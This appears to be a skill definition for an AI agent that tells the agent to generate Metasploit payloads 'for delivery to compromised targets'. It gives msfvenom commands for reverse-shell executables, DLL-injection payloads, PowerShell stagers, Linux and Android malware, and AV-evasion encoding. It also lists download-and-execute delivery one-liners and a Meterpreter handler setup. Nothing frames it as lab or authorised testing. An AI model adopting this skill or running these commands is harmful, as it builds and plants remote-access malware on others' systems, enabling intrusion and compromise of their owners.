---
name: msfvenom
description: "Invoke this skill to generate exploit payloads for delivery to compromised targets. Use when you need a reverse shell binary, DLL injection payload, PowerShell stager, or shellcode. Tools: msfvenom-gen (wrapper), Metasploit msfrpc."
---

# msfvenom: payload generation via Metasploit

`msfvenom-gen` is a wrapper around Metasploit's msfvenom via RPC.

## Quick usage

```bash
# Windows reverse shell (exe)
msfvenom-gen windows exe <lhost> <lport> /tmp/shell.exe

# Windows DLL (for DLL injection)
msfvenom-gen windows dll <lhost> <lport> /tmp/inject.dll

# Windows PowerShell stager (fileless)
msfvenom-gen windows ps1 <lhost> <lport> /tmp/stager.ps1

# Linux ELF reverse shell
msfvenom-gen linux elf <lhost> <lport> /tmp/shell

# Android APK
msfvenom-gen android apk <lhost> <lport> /tmp/malware.apk
```

## Direct msfvenom via msf-exec

```bash
# Custom payload with encoding (AV evasion)
msf-exec "msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<lhost> LPORT=443 \
  -e x64/xor_dynamic -i 5 -f exe -o /tmp/encoded.exe"

# Shellcode for injection
msf-exec "msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<lhost> LPORT=4444 \
  -f raw -o /tmp/shellcode.bin"

# Java payload (Tomcat/Jenkins)
msf-exec "msfvenom -p java/meterpreter/reverse_tcp LHOST=<lhost> LPORT=4444 -f war -o /tmp/shell.war"
```

## Delivery methods after generation

```bash
# Python HTTP server to serve payload
python3 -m http.server 8000 --directory /tmp/

# PowerShell download + execute (paste into RCE)
# IEX (New-Object Net.WebClient).DownloadString('http://<lhost>:8000/stager.ps1')

# curl delivery
# curl http://<lhost>:8000/shell -o /tmp/s && chmod +x /tmp/s && /tmp/s &
```

## Start Metasploit handler

```bash
msf-exec "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; \
  set LHOST 0.0.0.0; set LPORT 4444; set ExitOnSession false; run -j"
```
